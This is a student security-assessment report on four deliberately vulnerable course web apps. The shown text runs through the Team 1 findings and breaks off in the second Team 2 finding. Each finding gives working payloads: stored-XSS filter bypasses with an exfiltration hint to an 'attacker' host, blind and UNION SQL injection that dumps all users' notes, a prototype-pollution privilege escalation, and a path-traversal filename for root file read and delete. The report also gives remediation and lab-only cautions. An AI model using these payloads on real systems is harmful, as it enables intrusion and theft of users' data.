# Attack Phase — Vulnerability Assessment of Teams 1–4

Target set: `Team 1/`, `Team 2/`, `Team 3/`, `Team 4/` (vulnerable versions only).
Assignment: [Project assigment-v2-2026-10-29.pdf](Project%20assigment-v2-2026-10-29.pdf) — attack phase, §4 and §5.3.
Report revision: **v2** (2026-12-02). Replaces the v1 table-only version; every v1 finding was re-verified
against source and the corrections are listed in [§6](#6-corrections-to-v1).

> Language note: v1 was written in Dutch. v2 is in English (the assignment PDF is in English). If the
> submission must be Dutch, this file can be translated without changing any technical content.

---

## 0. How to read this report

### 0.1 Scope rules taken from the assignment

| Rule | Where | Consequence for this report |
|---|---|---|
| DoS/DDoS is out of scope | §3.1 | Resource-exhaustion issues are recorded only where they are a side effect of another finding, never as a primary finding. |
| Secrets in `.env` are considered **unavailable** to the attacking team | §3.4 (last line) | No finding below depends on knowing `BACKUP_KEY`, `SESSION_SECRET`, `VAULT_MAC_MASTER_KEY`, `OAUTH_CLIENT_SECRET`, DB passwords, etc. Where a shipped `.env` *changes application behaviour* (Team 3's `DEBUG`), that is called out as a deployment ambiguity, not as a secret leak. |
| We only have the vulnerable version | §4.3 | We **cannot** classify a finding as intended vs. unintended. Each finding below carries a *likely-intent* hint only as an aid to prioritising exploit work; it is a guess, not a result. |
| Exploit must show meaningful impact | §4.2 | Findings with no demonstrable security consequence are kept in the "verified non-issues" subsections so that no further time is spent on them. |

### 0.2 Severity scale

Qualitative, justified per finding. **Critical** = unauthenticated or single-request compromise of other
users' data. **High** = authenticated cross-user confidentiality/integrity break, or code execution in a
victim's session. **Medium** = real break requiring a non-trivial precondition. **Low** = weakened control
or defence-in-depth gap with no standalone impact. **Info** = observation, no impact.

### 0.3 Validation status vocabulary — read this before trusting any claim

The four applications were **not deployed** during this pass: Docker is installed on the host but WSL
integration is disabled in this environment (`docker` is not reachable from the Linux distro), and no JVM
is available. Nothing below has been exploited end-to-end against a running instance. What *was* done:

| Status | Meaning |
|---|---|
| **CONFIRMED-REPRO** | The vulnerable routine was executed locally, either by importing the team's own shipped source file, or by running the exact SQL on the same database engine, or via a line-by-line port of the shipped code. Output is quoted in [§5](#5-reproduction-evidence). The defect is proven; only the HTTP plumbing is unverified. |
| **CONFIRMED-CODE** | Mechanism and reachability established by reading the complete code path from the HTTP entry point to the sink. No hidden guard exists on that path. Needs one live request to become an exploit. |
| **NEEDS-LIVE** | Mechanism is sound but a browser, a real IdP, or multi-request state is required to demonstrate impact. |
| **REFUTED** | A plausible-looking issue (including three v1 claims) that does **not** hold. Documented so it is not re-investigated. |

---

## 1. Testing methodology (report section 1 per §5.3)

1. **Inventory and attack surface mapping.** Every source, template, config, Dockerfile and dependency
   manifest was enumerated per team (~11.2 kLOC total). Routing tables were extracted first
   (`src/server.js`, `apps/api/src/server.ts` + `routes/*`, `*/urls.py`, `@*Mapping` annotations) to get a
   complete list of HTTP entry points, then each entry point was traced to its data sink.
2. **Control-plane review before bug hunting.** For each app the four cross-cutting controls were located
   and characterised *first*: authentication (OIDC flow, session issuance/rotation), authorization (the
   single function that decides read/write/own), output encoding (the one function that escapes HTML), and
   request authenticity (CSRF). A missing or weak control here invalidates many downstream assumptions, so
   this ordering avoids false positives.
3. **Sink-driven search.** Grep sweeps for string-concatenated SQL, raw-HTML output
   (`<%- `, `th:utext`, `HttpResponse(f"...")`, `dangerouslySetInnerHTML`), filesystem path construction,
   crypto primitive construction (`createCipheriv`, `Cipher.getInstance`, `Fernet`, `PBEKeySpec`), command
   execution and deserialization. Every hit was followed back to a reachable entry point; unreachable hits
   were recorded as dead code.
4. **Control-flow verification of each candidate.** For each candidate the question asked was "which exact
   guard would stop this?", and that guard was then read. This is what produced the three refutations in
   §6 and the reachability negatives (e.g. Team 3's `raw_view` SQL, Team 4's storage path resolver).
5. **Local reproduction without the stack.** Where a defect lives in a pure function it was executed
   directly: Team 1's `src/security.js` was `import`ed into Node and driven with candidate payloads;
   Team 3's generated SQL was run against an in-memory SQLite with a replica schema and its
   MD5/Fernet key derivation re-run with the real `cryptography` library; Team 2's `sealBackup` nonce
   handling was re-implemented with `node:crypto` to measure the keystream reuse; Team 4's four-stage
   sanitizer was ported line-by-line to JavaScript and driven with payloads plus negative controls.
6. **Crypto review against the format, not the algorithm name.** Each backup format was reconstructed on
   paper (header, AAD, key derivation, nonce/IV derivation, MAC coverage) and checked for the standard
   failure classes: key/nonce reuse, missing authentication, key separation, KDF strength, and whether the
   file is bound to the user it will be restored into.
7. **Tooling.** Node 22 and Python 3.10 (`sqlite3`, `cryptography`) for reproduction, `pypdf`/`pdfminer`
   for the assignment, plus `grep`/`find`. No scanners were used; everything is source-driven.

**Still to do** (see `requirements.md`): deploy the four stacks and convert every CONFIRMED-* finding into
an executable exploit script, which §4.2 of the assignment requires and this pass does not yet provide.

---

## 2. Executive summary

| # | Team 1 (Node/Express/EJS/SQLite) | Exploit |
|---|---|---|
| T1-01 | Stored XSS in note content — markdown image URL re-decodes quotes, `/` separator defeats the `on*` filter | [script](exploits/team1/secure-notes/attack/t1-01-live-stored-xss.py) · [doc](exploits/team1/secure-notes/attack/t1-01-live-stored-xss.md) |
| T1-02 | Blind SQL injection in backup export `ORDER BY` (`sort` parameter) | [script](exploits/team1/secure-notes/attack/t1-02-live-sqli-backup-sort.py) · [doc](exploits/team1/secure-notes/attack/t1-02-live-sqli-backup-sort.md) |
| T1-03 | Prototype pollution in note preferences → viewer gains edit/delete/share | [script](exploits/team1/secure-notes/attack/t1-03-live-prototype-pollution.py) · [doc](exploits/team1/secure-notes/attack/t1-03-live-prototype-pollution.md) |
| T1-04 | Login CSRF — OAuth `state` not bound to the browser; ID-token `nonce` check disabled | [script](exploits/team1/secure-notes/attack/t1-04-live-login-csrf.py) · [doc](exploits/team1/secure-notes/attack/t1-04-live-login-csrf.md) |
| T1-05 | Backup uses unauthenticated AES-256-CBC under one server-wide key — **and the import endpoint is a padding oracle** (raised from Medium in Part D, see §8) | [script](exploits/team1/secure-notes/attack/t1-05-live-backup-padding-oracle.py) · [doc](exploits/team1/secure-notes/attack/t1-05-live-backup-padding-oracle.md) |

| # | Team 2 (Fastify/Next.js/Postgres/Keycloak) | Exploit |
|---|---|---|
| T2-01 | SQL injection in help search → every user's notes in one request | [script](exploits/team2/notevault/t2-01-sqli-help-search.py) · [doc](exploits/team2/notevault/t2-01-sqli-help-search.py.md) |
| T2-02 | Backup restore stores the attacker-controlled filename as the storage path → arbitrary file read **and** arbitrary file delete, as root | [script](exploits/team2/notevault/t2-02-backup-import-arbitrary-file-read.py) · [doc](exploits/team2/notevault/t2-02-backup-import-arbitrary-file-read.py.md) |
| T2-03 | AES-256-GCM nonce reused for every item in a backup → plaintext recovery without the passphrase | [script](exploits/team2/notevault/t2-03-backup-gcm-nonce-reuse.py) · [doc](exploits/team2/notevault/t2-03-backup-gcm-nonce-reuse.py.md) |
| T2-04 | Write-share recipients can list, add, change and revoke the owner's shares | [script](exploits/team2/notevault/t2-04-write-share-privilege-escalation.py) · [doc](exploits/team2/notevault/t2-04-write-share-privilege-escalation.py.md) |
| T2-05 | Process-global `lastChallenge` fallback in the OIDC callback → login CSRF | [script](exploits/team2/notevault/t2-05-login-csrf-global-challenge.py) · [doc](exploits/team2/notevault/t2-05-login-csrf-global-challenge.py.md) |

| # | Team 3 (Django 5.2) | Exploit |
|---|---|---|
| T3-01 | `/smart/search/` — unauthenticated, unfiltered, string-concatenated SQL **and** raw HTML output | [script](exploits/team3/mysite/t3-01-search-sqli.py) · [doc](exploits/team3/mysite/t3-01-search-sqli.py.md) |
| T3-02 | `/debug/` logs you in as any username, no password, CSRF-exempt (`/admin/debug/` is shadowed by `admin.site.urls` — corrected in Part D, see §8) | [script](exploits/team3/mysite/t3-02-debug-login-auth-bypass.py) · [doc](exploits/team3/mysite/t3-02-debug-login-auth-bypass.py.md) |
| T3-03 | `/smart/raw/<pk>/` — unauthenticated read of any note by id + raw HTML output | [script](exploits/team3/mysite/t3-03-raw-view-idor.py) · [doc](exploits/team3/mysite/t3-03-raw-view-idor.py.md) |
| T3-04 | `CsrfViewMiddleware` removed from `MIDDLEWARE` → no CSRF protection anywhere | [script](exploits/team3/mysite/t3-04-missing-csrf-protection.py) · [doc](exploits/team3/mysite/t3-04-missing-csrf-protection.py.md) |
| T3-05 | "Protected" backup is broken: MD5→16-byte Fernet key raises; only plaintext JSON export works; import has no integrity check | [script](exploits/team3/mysite/t3-05-backup-crypto-failure.py) · [doc](exploits/team3/mysite/t3-05-backup-crypto-failure.py.md) |
| T3-06 | Attachments served from `/media/` by `django.views.static.serve` with no authorization | [script](exploits/team3/mysite/t3-06-media-missing-authorization.py) · [doc](exploits/team3/mysite/t3-06-media-missing-authorization.py.md) |
| T3-07 | Any file type can be uploaded and is served same-origin with a guessed `Content-Type` → stored HTML/JS | [script](exploits/team3/mysite/t3-07-unrestricted-upload-stored-xss.py) · [doc](exploits/team3/mysite/t3-07-unrestricted-upload-stored-xss.py.md) |
| T3-08 | `DEBUG` coercion bug: the documented `DEBUG=False` evaluates to `True` | [script](exploits/team3/mysite/t3-08-debug-flag-coercion.py) · [doc](exploits/team3/mysite/t3-08-debug-flag-coercion.py.md) |

| # | Team 4 (Spring Boot 4.1 / Thymeleaf / Postgres) | Exploit |
|---|---|---|
| T4-01 | Stored XSS — the HTML serializer **decodes** entities in attribute values; `title` is unvalidated; macros add attributes after the policy pass | [script](exploits/team4/ciphervault/attack/t4-01-live-stored-xss.py) · [doc](exploits/team4/ciphervault/attack/t4-01-live-stored-xss.md) |
| T4-02 | Blind SQL injection in the relevance `ORDER BY` via `sort similarity("…")` | [script](exploits/team4/ciphervault/attack/t4-02-live-sqli-order-by.py) · [doc](exploits/team4/ciphervault/attack/t4-02-live-sqli-order-by.md) |
| T4-03 | Citation-transitivity authorization bypass → read another user's note | [script](exploits/team4/ciphervault/attack/t4-03-live-citation-authz-bypass.py) · [doc](exploits/team4/ciphervault/attack/t4-03-live-citation-authz-bypass.md) |
| T4-04 | `sessionFixation().none()` — session id is not rotated on login | [script](exploits/team4/ciphervault/attack/t4-04-live-session-fixation.py) · [doc](exploits/team4/ciphervault/attack/t4-04-live-session-fixation.md) |
| T4-05 | Backup manifest and payload frames share one AES-GCM key **and** IV | [script](exploits/team4/ciphervault/attack/t4-05-live-backup-keystream-reuse.py) · [doc](exploits/team4/ciphervault/attack/t4-05-live-backup-keystream-reuse.md) |
| T4-06 | Blob dedup reference counting desynchronised on import → destroys another user's attachment | [script](exploits/team4/ciphervault/attack/t4-06-live-blob-refcount-desync.py) · [doc](exploits/team4/ciphervault/attack/t4-06-live-blob-refcount-desync.md) |

---

## 3. Findings

### Team 1 — `Team 1/` (Node 24, Express 5, EJS, better-sqlite3, Keycloak OIDC)

---

#### T1-01 — Stored XSS in note content via the markdown image renderer

**Description.** `renderContent()` HTML-escapes the note body first, then rewrites `![alt](url)` into
`<img src="${decodeQuotes(url)}" alt="${alt}">`. `decodeQuotes()` turns `&quot;` and `&#39;` back into
real `"` and `'`, so a quote typed in the note body is restored *inside* an HTML attribute and terminates
it. The only compensating control is a post-pass that rewrites ` on…=` to ` data-on…=`, and that regex
requires an ASCII whitespace character before `on`. HTML lets `/` separate attributes, and `/` is not
`\s`, so `x"/onerror="…` passes the filter and parses as an event handler in every browser.

**Severity: High.** Script execution in the session of any user a note is shared with. The session cookie
is `httpOnly`, but the per-session CSRF token is rendered into every form on the page, and the app's CSP
explicitly allows inline handlers, so the payload can act as the victim for all note, share and delete
operations.

**Location.**
- `Team 1/src/security.js:30-37` — `renderContent()`; line 34 is the `decodeQuotes(url)` interpolation, line 35 the `on*` filter.
- `Team 1/src/security.js:6-8` — `decodeQuotes()`.
- `Team 1/views/note.ejs:27` — `<div class="note-content"><%- note.contentHtml %></div>` (unescaped sink).
- `Team 1/src/server.js:203` — `note.contentHtml = security.renderContent(note.content)`.
- `Team 1/src/server.js:202,204` — note create/update; `content` is only length-clamped, never sanitised
  (unlike `title`, which goes through `sanitizeTitle`).
- `Team 1/src/server.js:36` — CSP with `scriptSrc: 'unsafe-inline' 'unsafe-eval'` and
  `scriptSrcAttr: 'unsafe-inline'`.

**Evidence (CONFIRMED-REPRO).** `security.js` was imported into Node and driven directly — see
[§5.1](#51-team-1--renderContent-and-prototype-pollution). The `on*` filter works for the obvious payload
and is bypassed by the `/` separator:

```
IN : ![a](x" onerror="alert(1))   OUT: <img src="x" data-onerror="alert(1" alt="a">   <- filtered
IN : ![a](x"/onerror="alert(1))   OUT: <img src="x"/onerror="alert(1" alt="a">        <- NOT filtered
```

A constraint worth knowing for the exploit: the image URL ends at the **first `)`**, so the handler body
cannot contain a literal `)`. Parenthesis-free arbitrary JS is still reachable by navigating to a
`javascript:` URL whose parentheses are written as JS string escapes:

```
stored note content:
![a](x"/onerror="location='javascript:alert(1)')

rendered HTML (verified):
<img src="x"/onerror="location='javascript:alert(1)'" alt="a">
```

`eval("'javascript:alert\\u00281\\u0029'")` was evaluated and returns the string `javascript:alert(1)`.
Note that `'` must be typed literally in the note (the escaper produces `&#39;`, which `decodeQuotes`
restores); a literal `&#39;` typed by the user becomes `&amp;#39;` and does **not** work.

**Impact.** Full control of the victim's vault UI: read every note the victim can see, exfiltrate the CSRF
token, re-share the victim's notes to an attacker account, delete notes. CSP restricts `img-src`/`connect-src`
to `'self'`, so exfiltration should use top-level navigation (`location = '//attacker/?'+data`), which CSP
does not cover.

**Prerequisites.** An account (self-registration is available through Keycloak) and one note shared with
the victim — which is core advertised functionality, so no extra privilege is needed.

**Safe validation.** In the lab only: `testuser1` creates a note whose body is the payload above with
`alert(document.domain)` replaced by a fetch to a local listener, shares it with `testuser2`, then
`testuser2` opens `/notes/<id>` in a browser. Keep the payload inside the lab origin; do not point the
exfiltration at any third-party host.

**Remediation.** Delete `decodeQuotes` and never re-introduce decoded user data into markup — build the
`<img>` with a DOM/templating API, or percent-encode the URL and validate its scheme against an allowlist.
Replace the `on*`-rewriting blocklist with an allowlist-based sanitiser (e.g. DOMPurify) run once on
output, and drop `unsafe-inline`/`unsafe-eval` from the CSP so a residual injection cannot execute.

**Status:** CONFIRMED-REPRO (sanitiser bypass proven on the shipped code; browser execution NEEDS-LIVE).
*Likely intent: intended (the "Injection" category).*

---

#### T1-02 — Blind SQL injection in the backup-export sort order

**Description.** `exportRows()` interpolates the sort order straight into the statement:
`... ORDER BY ${order}`. `order` comes from `req.body.sort` filtered only by `sortGuard`, a keyword
blocklist. The blocklist stops `union`, `insert`, `update`, `delete`, `drop`, `substr`, `hex`, `like`,
`cast`, `char`, `--`, `/*` and `;`, but it does **not** stop `select`, `count`, `from`, `where`, `limit`,
parentheses, string literals or comparison operators — which is everything needed for a full
lexicographic extraction.

**Severity: High.** Any authenticated user can read arbitrary rows from the SQLite database (other users'
note titles and bodies, usernames, e-mail addresses, session ids and CSRF tokens in the `sessions` table)
one bit per request. The channel is blind, which raises the request count but not the ceiling.

**Location.**
- `Team 1/src/security.js:60-65` — `exportRows()`; the interpolation is on lines 62 and 64.
- `Team 1/src/server.js:211` — `POST /backup/export`, `sortGuard(req.body.sort)`.
- `Team 1/src/server.js:86,88` — `sqlBlock` regex and `sortGuard`.

**Evidence (CONFIRMED-REPRO).** Both halves were measured — see
[§5.2](#52-team-1--sortGuard-bypass-and-the-order-by-oracle). The guard lets the useful payloads through:

```
ALLOWED   1 LIMIT 1+(SELECT count(*) FROM users WHERE email > 'm')
ALLOWED   1 LIMIT (SELECT count(*) FROM notes n2 WHERE n2.content > 'a')
BLOCKED   title; DROP TABLE notes
BLOCKED   1 UNION SELECT 1
```

and the payload changes the result set on a real SQLite with the same schema:

```
ORDER BY updated_at                                          -> 2 rows, 10 chars of payload
ORDER BY 1 LIMIT 1+(SELECT count(*) ... content > 'T')       -> 2 rows, 10 chars   (predicate true)
ORDER BY 1 LIMIT 1+(SELECT count(*) ... content > 'U')       -> 1 row,   4 chars   (predicate false)
```

**Impact.** The oracle is the **length of the returned backup blob**: the injected `LIMIT` changes how
many of the attacker's own notes are exported, and AES-CBC leaks plaintext length to 16-byte granularity.
Create two own notes of very different sizes and each request yields one reliable bit. Binary search with
`>`/`<` on a target column recovers full strings without needing `substr`. A second, independent channel is
timing (an expensive correlated subquery in `ORDER BY`).

**Prerequisites.** Any authenticated account plus the session's CSRF token (both available to a normal
user); two own notes of distinct sizes to make the length oracle unambiguous.

**Safe validation.** `POST /backup/export` with `sort=1 LIMIT 1+(SELECT count(*) FROM users WHERE
username > 'm')` and compare `Content-Length` against the baseline `sort=updated_at`. Read-only; no
blocked keyword is needed, so nothing is written or dropped.

**Remediation.** Do not interpolate sort orders. Map the request value through a fixed allowlist
(`{updated_at, created_at, title} × {ASC, DESC}`) to a constant SQL fragment and reject anything else;
delete `sqlBlock`/`sortGuard` — a keyword blocklist is not a boundary.

**Status:** CONFIRMED-REPRO (guard bypass and SQL behaviour proven; end-to-end bit extraction NEEDS-LIVE).
*Likely intent: intended (Injection).*

---

#### T1-03 — Prototype pollution in note preferences → authorization bypass

**Description.** `PATCH /api/notes/:id/prefs` merges the raw JSON request body into a per-note preference
object with a recursive `merge()` that walks `for (const key in source)` and, for an object value, recurses
into `target[key]` when it already exists. `JSON.parse` makes `__proto__` a real own enumerable property,
so `{"__proto__":{"collaborativeSharing":true}}` causes `merge(Object.prototype, {...})` and sets
`Object.prototype.collaborativeSharing = true` for the whole process. Both permission predicates are
written as `role === … || features.collaborativeSharing === true`, and `features` is a plain object, so
after pollution `canEdit()` and `canManage()` return `true` for **every** role.

**Severity: High.** Persistent (until restart), process-wide privilege escalation: everyone holding a
read-only share is silently promoted to editor *and* owner-equivalent for edit, delete and share
management.

**Location.**
- `Team 1/src/server.js:42-49` — `merge()`.
- `Team 1/src/server.js:66-79` — `updatePrefs()`; `prefsPayloadAllowed()` (lines 50-65) does not reject `__proto__`.
- `Team 1/src/server.js:208` — the `PATCH /api/notes/:id/prefs` route.
- `Team 1/src/security.js:67-69` — `features`, `canEdit`, `canManage`.
- Consumers: `server.js:204` (edit), `:205` (delete), `:206` (share), `:209` (attachment upload).

**Evidence (CONFIRMED-REPRO).** The real `canEdit`/`canManage` were imported from the team's
`src/security.js` and the server's `merge`/`prefsPayloadAllowed` replicated verbatim — see
[§5.1](#51-team-1--renderContent-and-prototype-pollution):

```
own __proto__ prop present: true
prefsPayloadAllowed:        true          <- the size/depth guard does not stop it
before: canEdit('viewer')=false  canManage('viewer')=false
after : canEdit('viewer')=true   canManage('viewer')=true
Object.prototype.collaborativeSharing = true
JSON.stringify(candidate) = {}            <- the 8 KiB budget check still passes
```

**Impact.** A viewer can rewrite and delete the owner's note (integrity, availability) and re-share it to
arbitrary accounts (confidentiality). `access()` still requires an existing share or ownership, so this
does **not** by itself reach notes that were never shared — that is the honest ceiling.

A possible escalation, **not confirmed**: EJS is the view engine and `res.render` passes a plain options
object, so a polluted `Object.prototype.outputFunctionName` / `settings['view options']` is a documented
EJS RCE gadget. EJS 3.1.10 added `hasOwnProperty` guards to `shallowCopyFromList`/`shallowCopy` and a
null-prototype opts copy, so this is probably closed; it must be tested against the actually installed
`node_modules` before it is claimed.

**Prerequisites.** Any authenticated account, its CSRF token, and access to one note (even a read-only
share) so that `access()` returns a row for the `PATCH`.

**Safe validation.** `PATCH /api/notes/<a note you can see>/prefs` with body
`{"__proto__":{"collaborativeSharing":true}}` and the `x-csrf-token` header, then attempt
`POST /notes/<a note shared read-only with you>` and observe 302 instead of 403. Pollution is global —
restart the container afterwards, and do not run this on anything but the lab instance.

**Remediation.** Reject `__proto__`, `constructor` and `prototype` keys in the merge (or use
`Object.create(null)` / `structuredClone` targets and `Object.hasOwn` iteration). Independently, stop
expressing authorization as `role === x || someFlag`: feature flags must not be able to grant permissions,
and the flag object should be frozen and read from a non-prototype-reachable source.

**Status:** CONFIRMED-REPRO (pollution and the permission flip proven; the HTTP route and EJS escalation
NEED-LIVE). *Likely intent: intended (Authorization).*

---

#### T1-04 — Login CSRF: the OAuth login attempt is not bound to the browser

**Description.** `loginUrl()` stores the login attempt together with a `browser_id` taken from an
`httpOnly` cookie, and `callback()` *passes* that browser id to `consumeLoginAttempt(db, state, browserId)` —
but the function is declared `consumeLoginAttempt(db, state)` and looks the attempt up by `state` alone.
The third argument is discarded, so the `state`/PKCE pair is not bound to the browser that started the
flow. Separately, `verifyNonce` is the constant `false`, so the guarded ID-token `nonce` comparison never
executes.

**Severity: High.** An attacker can force a victim's browser into the attacker's authenticated session
(login CSRF / session-forcing). Everything the victim subsequently writes lands in the attacker's vault,
and the victim sees a plausible, working application.

**Location.**
- `Team 1/src/security.js:53-58` — `consumeLoginAttempt(db, state)`, two parameters.
- `Team 1/src/oidc.js:57` — called with three arguments.
- `Team 1/src/security.js:97` — `export const verifyNonce = false`.
- `Team 1/src/oidc.js:64` — `if (security.verifyNonce && payload.nonce !== attempt.nonce)`.
- `Team 1/src/server.js:198` — `GET /auth/callback` (no CSRF defence; a GET, as OAuth requires).
- `Team 1/src/server.js:123` — the `browser` cookie that is set but never checked.

**Evidence (CONFIRMED-CODE).** The arity mismatch is unambiguous and there is no other consumer of
`browser_id`: `grep -rn "browser_id\|browserId" src/` yields only the write in `saveLoginAttempt`, the
row-to-object mapping in `consumeLoginAttempt`, and the ignored call argument. `login_attempts` is keyed
on `state` only (`src/db.js:12`), and the row is deleted on first use, so the attack is single-shot per
initiated login — which is sufficient.

**Impact.** Confidentiality and integrity of anything the victim writes after being forced into the
attacker's session; also a phishing primitive (the victim is logged in "as themselves" from their point of
view). The missing `nonce` validation removes the second-line defence against authorization-code/ID-token
injection in the same flow.

**Prerequisites.** The attacker starts a login, completes it at Keycloak up to the redirect, captures the
`code`+`state` from their own redirect, and gets the victim to make one top-level GET to
`/auth/callback?code=…&state=…`. `sameSite: lax` on the session cookie does not help: this is a top-level
GET navigation, and the callback *creates* the session rather than relying on an existing one.

**Safe validation.** Two browser profiles in the lab. Profile A starts `/login`, stops at the redirect and
copies the query string. Profile B (logged out) opens `/auth/callback?code=…&state=…` and lands on
`/` as user A. Confirms the binding gap without touching anyone's real data.

**Remediation.** Add `AND browser_id = ?` to the `consumeLoginAttempt` lookup (and fix the signature), or
store the attempt in a signed cookie. Delete the `verifyNonce` flag and always compare `payload.nonce` to
the stored nonce. Both must fail closed.

**Status:** CONFIRMED-CODE. *Likely intent: intended (Authentication).*

---

#### T1-05 — Backups are encrypted with unauthenticated AES-256-CBC under one server-wide key

**Description.** `encryptBackup`/`decryptBackup` use `aes-256-cbc` with a random IV prepended to the
ciphertext and **no MAC**. The key is `BACKUP_KEY` from the environment: one key for the whole
installation, identical for every user, with no per-user key separation and no derivation from a
user-supplied passphrase. The only thing tying a backup to a user is a plaintext `owner` field inside the
malleable ciphertext.

**Severity: Medium.** The construction is cryptographically unsound (CWE-353 missing integrity check,
CWE-321-adjacent shared static key, no key separation) and the "protected backup" required by §2.1 does
not actually protect the user: they cannot choose or change the protecting secret, and a single key
compromise exposes and lets an attacker forge every user's backup. Rated Medium rather than High because
no *cross-user* exploit is reachable from the vulnerable version alone — see below.

**Location.** `Team 1/src/security.js:76-82` (`encryptBackup`), `:84-95` (`decryptBackup`);
`Team 1/src/server.js:16-17` (key loading), `:211` (export), `:212` (import and the `parsed.owner !==
req.user.id` check).

**Evidence (CONFIRMED-CODE).** CBC with no authentication tag is malleable by construction: flipping bits
in the IV rewrites plaintext block 0 exactly, and flipping bits in ciphertext block *n−1* rewrites block
*n* at the cost of randomising block *n−1*.

**Impact.** (a) An attacker who can modify a backup file in transit or at rest can alter its decrypted
contents without detection, limited by the garbling constraint. (b) Any compromise or leak of
`BACKUP_KEY` decrypts and forges every user's backups, for all time — there is no per-user or per-file key
material. (c) The user has no way to protect their own export.

**Explicitly refuted sub-claims** (so these are not pursued):
- *Re-targeting another user's backup to yourself.* The `owner` value spans plaintext bytes 10–45, i.e.
  blocks 0–2. Block 0 can be rewritten freely via the IV but only if its original plaintext is known (it
  contains the first 6 characters of the victim's OIDC `sub`), and blocks 1–2 cannot be changed without
  randomising blocks 0–1 and destroying the JSON. The equality check therefore holds. Not exploitable.
- *Padding oracle.* Bad padding, bad JSON and an owner mismatch all return HTTP 400 with the byte-identical
  body `Backup could not be processed` (`server.js:212`, `security.js:93`). No oracle.

**Prerequisites.** For (a): write access to a backup file. For (b): the key, which §3.4 places out of scope.

**Safe validation.** Export your own backup, flip one bit of the IV, re-import, and show the import is
accepted/rejected purely on JSON validity rather than on any integrity check. Lab data only.

**Remediation.** Use authenticated encryption (AES-256-GCM or XChaCha20-Poly1305) with a per-file random
nonce; derive the key from a user-supplied passphrase with Argon2id or scrypt plus a per-file random salt;
bind the owner identity into the AAD so a re-targeted file fails authentication rather than a string
comparison.

**Status:** CONFIRMED-CODE for the weakness; cross-user import bypass REFUTED.
*Likely intent: intended (Cryptography) — note the hardened version may well fix this with GCM, so an
exploit that only proves malleability may not survive the hardened build.*

---

### Team 2 — `Team 2/` (Fastify 5 API, Next.js 15 web, PostgreSQL 17, Keycloak 26)

---

#### T2-01 — SQL injection in the help-article search

**Description.** `helpRepository.search()` builds `where title ilike '%${pattern}%' or body ilike
'%${pattern}%'` by string concatenation. `pattern` is produced by `escapeLikePattern()`, which escapes
`\`, `%` and `_` — the LIKE **wildcards** — and does not escape the single quote that delimits the SQL
string. The comment above it ("Escapes the LIKE wildcards…") describes exactly what it does and exactly
what the problem is.

**Severity: Critical.** One authenticated request returns every note of every user. No elevated role is
needed; self-registration is enabled on the realm.

**Location.** `Team 2/apps/api/src/help/repository.ts:16-18` (`escapeLikePattern`), `:36-42` (the
concatenated statement); reachable from `Team 2/apps/api/src/routes/help.ts:10-18`
(`POST /help/search`, `requireUser` only, body `{q: string ≤ 200}`).

**Evidence (CONFIRMED-CODE).** The rendered statement was produced with the team's own escaper — see
[§5.3](#53-team-2--help-search-injection-and-gcm-nonce-reuse). Two details that an exploit must respect
and that are easy to get wrong:

1. The payload is substituted **twice** (once per `ilike`), so a naive `-- ` comment leaves `limit $1`
   unused and PostgreSQL rejects the bind. The payload must keep the statement valid at both sites.
2. `_` is escaped to `\_`, so the payload may not contain an underscore: `created_at`, `owner_id` and
   `help_articles` cannot be written literally. A table alias with a column list avoids this.

A probe and a full-extraction payload that satisfy both constraints (142 chars, under the 200-char cap,
containing no `_`, `%` or `\`):

```
probe: ' or 'a'='a
dump : ' union all select n.a,u.username,n.title,n.body,now() from notes n(a,owner,title,body,e,f) join users u on u.id=n.owner where 'x'='x
```

Rendered (verified, no backslash mangling):

```sql
select id, topic, title, body, created_at as "createdAt" from help_articles
where title ilike '%' union all select n.a,u.username,n.title,n.body,now()
       from notes n(a,owner,title,body,e,f) join users u on u.id=n.owner where 'x'='x%'
   or body ilike '%' union all select n.a,u.username,n.title,n.body,now()
       from notes n(a,owner,title,body,e,f) join users u on u.id=n.owner where 'x'='x%'
order by topic asc limit $1
```

Branch 2's `body` resolves to the aliased `notes.content`, so `body ilike '%'` is true for every row and
the branch returns all notes joined to their owner; branch 3's `'x'='x%'` is false and contributes nothing.
Column types line up (uuid, text, text, text, timestamptz).

**Impact.** Disclosure of all users' note titles and bodies, usernames and e-mail addresses — the
application's entire confidentiality property. `limit $1` caps a single response at 20 rows; paging via an
added predicate retrieves the rest. The route wraps the call in `try/catch` and returns `[]` on error
(`routes/help.ts:12-17`), which costs the attacker the error messages but not the UNION channel.

**Prerequisites.** Any authenticated account (`alice`/`alice` in the demo realm, or self-registration).

**Safe validation.** `POST /api/help/search` with `{"q":"' or 'a'='a"}` and compare against a nonsense
term: the injection returns all five seeded help articles instead of none. That alone proves the injection
without reading anyone's notes. Run the UNION payload only against lab accounts you created.

**Remediation.** Pass the search term as a bound parameter and keep the wildcard escaping for the LIKE
semantics: `where title ilike $2 or body ilike $2` with `['%' + escapeLikePattern(term) + '%']` and an
explicit `escape '\'`. Never build a `WHERE` clause by concatenation.

**Status:** CONFIRMED-CODE (injection indisputable, payload constructed and rendered; one live request to
confirm). *Likely intent: intended (Injection).*

---

#### T2-02 — Backup restore writes the user-controlled filename into `storage_path` → arbitrary file read and delete

**Description.** `attachmentStorage.save()` returns a random UUID storage key, and the restore path
captures it in `storageKey` (and in the `written` rollback list) — but the `insert into attachments`
statement binds `attachment.filename` to the `storage_path` column instead of `storageKey`:

```ts
// backup/service.ts:218-224
const storageKey = await attachmentStorage.save(attachment.data)
written.push(storageKey)
await client.query(
  `insert into attachments (note_id, filename, mime_type, size, storage_path) values ($1,$2,$3,$4,$5)`,
  [noteId, attachment.filename, attachment.mimeType, attachment.data.length, attachment.filename],
) //                                                                           ^^^^^^^^^^^^^^^^^^^ should be storageKey
```

Every later read and delete resolves that value with `join(config.uploadDir, key)`, and `cleanFilename()`
strips only control characters — not `/` and not `..`. A filename of `../../../../etc/passwd` therefore
resolves to `/etc/passwd`.

**Severity: Critical.** Authenticated arbitrary file read and arbitrary file deletion with the API
process's privileges, which are `root`. A single HTTP GET returns the file body.

**Location.**
- `Team 2/apps/api/src/backup/service.ts:223` — the wrong bind parameter.
- `Team 2/apps/api/src/attachments/storage.ts:18-24` — `read(key)` → `readFile(join(uploadDir, key))`.
- `Team 2/apps/api/src/attachments/storage.ts:26-28` — `remove(key)` → `rm(join(uploadDir, key), {force:true})`.
- `Team 2/apps/api/src/attachments/metadata.ts:6-9` — `cleanFilename()`: no path handling.
- `Team 2/apps/api/src/backup/format.ts:89` — `filename: z.string().min(1).max(255)`: no path validation.
- Read sink: `Team 2/apps/api/src/routes/attachments.ts:75-89` (`GET /notes/:id/attachments/:attachmentId`).
- Delete sinks: `routes/attachments.ts:91-97` and `routes/notes.ts:45-54` (note delete).

